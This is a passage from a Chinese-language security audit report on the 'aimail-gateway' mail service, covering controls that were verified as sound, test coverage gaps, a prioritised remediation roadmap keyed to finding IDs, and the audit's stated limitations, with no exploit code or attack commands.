- **凭证密封设计**：独立 domain label 派生 seal key、AES-256-GCM、确定性 nonce 绑定明文；缺 root key 时 fail-closed；DB 加密 key 使用不同 label（[seal.rs:35-108](/Users/metercai/Desktop/chains/aimail-gateway/src/core/api/seal.rs#L35-L108)、[main.rs:98-126](/Users/metercai/Desktop/chains/aimail-gateway/src/main.rs#L98-L126)）。
- **白名单基础逻辑**：模式长度上限 128、`regex::escape` 转义、锚定、大小写不敏感；空规则默认拒绝；无匹配默认拒绝；per-RCPT 检查函数本身存在（问题在聚合布尔值）。
- **无开放中继**：RCPT 仅接受已注册地址/persona 或存在的 board 地址；外部域名不会转发。
- **出站头编码**：lettre 对 Subject/Message-ID/References/显示名做 RFC2047 编码，CR/LF 不会直接注入新头；地址经 `Address`/`Envelope` 校验。
- **附件落盘路径（正常路径）**：使用 `sha256(sender)[..16]/uuid.extension`，文件名本身不直接进入路径（问题在于 send API 接受客户端 `attachment_id` 后未做 metadata 校验）。
- **API key / 激活码随机性**：API key 32 字节 CSPRNG；激活码约 96 bit 熵。
- **Board token 迁移实现**：加盐 SHA-256 + 常量时间比较；role 白名单和短 ID 原子分配有效（问题在默认明文窗口与返回字段）。
- **SSE / 部分队列资源限制**：`max_sse_connections`、`connect_snapshot_bytes`、ack ids 上限、pending limit clamp；`claim_ready` / `flip_readying_to_ready` 的 CAS 有效（问题在 tick 未 claim 与 `sending` 无恢复）。
- **HTTP 鉴权路由覆盖**：`api` 路由整组在 `route_layer(auth_layer)` 之后；BaseRouterHook 的 batch 路由有独立 auth layer；未发现“漏挂中间件”的主 API 路由。真正的问题是 handler 内部对象归属与公开设计。

---

## 9. 验证、测试与缺口

- `cargo test --locked` 通过：lib 487、health 1、集成 1（`tests/v4_gateway_anchor.rs`）。测试数量看似较多，但主要是单元级测试；上述高危漏洞均未被现有测试覆盖。
- 没有针对认证/租户隔离/路径穿越/重放/SSRF/DoS 的端到端安全测试或 fuzz harness。
- SQLCipher 特性不在默认构建/不参与 CI；`cargo audit`/`cargo deny`/secret scanning 未接入。
- `tests/` 在 `.gitignore` 中，新增集成测试默认不会被跟踪。
- 自动化测试无法替代对真实 SMTP/HTTP 边界的动态验证；本报告未对生产发起攻击流量。

---

## 10. 修复路线图（建议）

### 0–24 小时（P0：先止血）

1. **C-01/C-02/M-05**：统一附件元数据校验与路径推导；禁用客户端提供的 `attachment_id`/`filename` 作为路径来源；删除流程只接受受信元数据。
2. **C-03**：移除/改为鉴权的 `/api/v1/public/outbox`；修复 `LIKE` 转义。
3. **C-04**：拒绝为已存在地址签发/兑换自助激活码；`apply-address` 必须验证目标地址控制权或管理员授权。
4. **C-05**：rename 全部改参数化；移除 `assert!` 白名单校验。
5. **C-06/C-07**：修复 key 创建层级与目标归属校验；限制 address/domain key 的 scope 组合。
6. **C-08**：按 RCPT 维护白名单授权集合。
7. **C-09**：逐接口加 `system_id` 归属校验；把 SystemAdmin 从全局 bypass 中移除。

### 1 周内（P1）

- **H-02/H-03/H-04/H-05**：board 创建分支、redacted member DTO、board_id 校验、认证前不得打开 DB、跨网关成员同步认证。
- **H-06**：bounce 不做未认证破坏性删除，增加来源/认证校验。
- **H-08/H-09**：MIME 深度/part 限制、SMTP 有界读取、会话/速率限制。
- **H-10**：webhook URL 解析统一用 `url` 库、IPv4-mapped 检查、禁止重定向。
- **H-11**：统一出站内部收件人分类。
- **H-12**：HTTP 并发/超时/限流/流式上传。
- **H-13**：agent-setup 使用服务端固定 URL 并正确处理 shell 转义。
- **H-14**：默认回环绑定、强制 TLS、默认开启 replay 保护（修复缓存键后）。

### 2–4 周内（P2）

- M-01…M-18 的纵深防御、激活码/附件/日志/密钥部署加固；
- 补齐安全测试、fuzz、依赖审计；
- 升级依赖/CI Action 固定与发布签名。

---

## 11. 审计限制

- 本次为静态审计 + 局部内存复现，未对运行中的实例发送真实 SMTP/HTTP 利用流量，也未测试远程 chain-owner/链上 DID 服务的实际部署差异。
- 严重度基于代码路径、默认配置与可达到的边界；生产部署若额外加了反向代理认证、网络隔离、出站过滤、SPF/DKIM 网关或 WAF，部分前置条件可能被削弱，但 **C-01/C-02/C-03/C-04/C-05/C-06/C-07/C-08/C-09** 的代码缺陷本身不会因此自动消失。
- 发现的编号/行号基于基线 `04ca1c7`；后续改动可能使行号偏移。

---

*报告生成：2026-12-18 · aimail-gateway v1.3.0 (04ca1c7)*
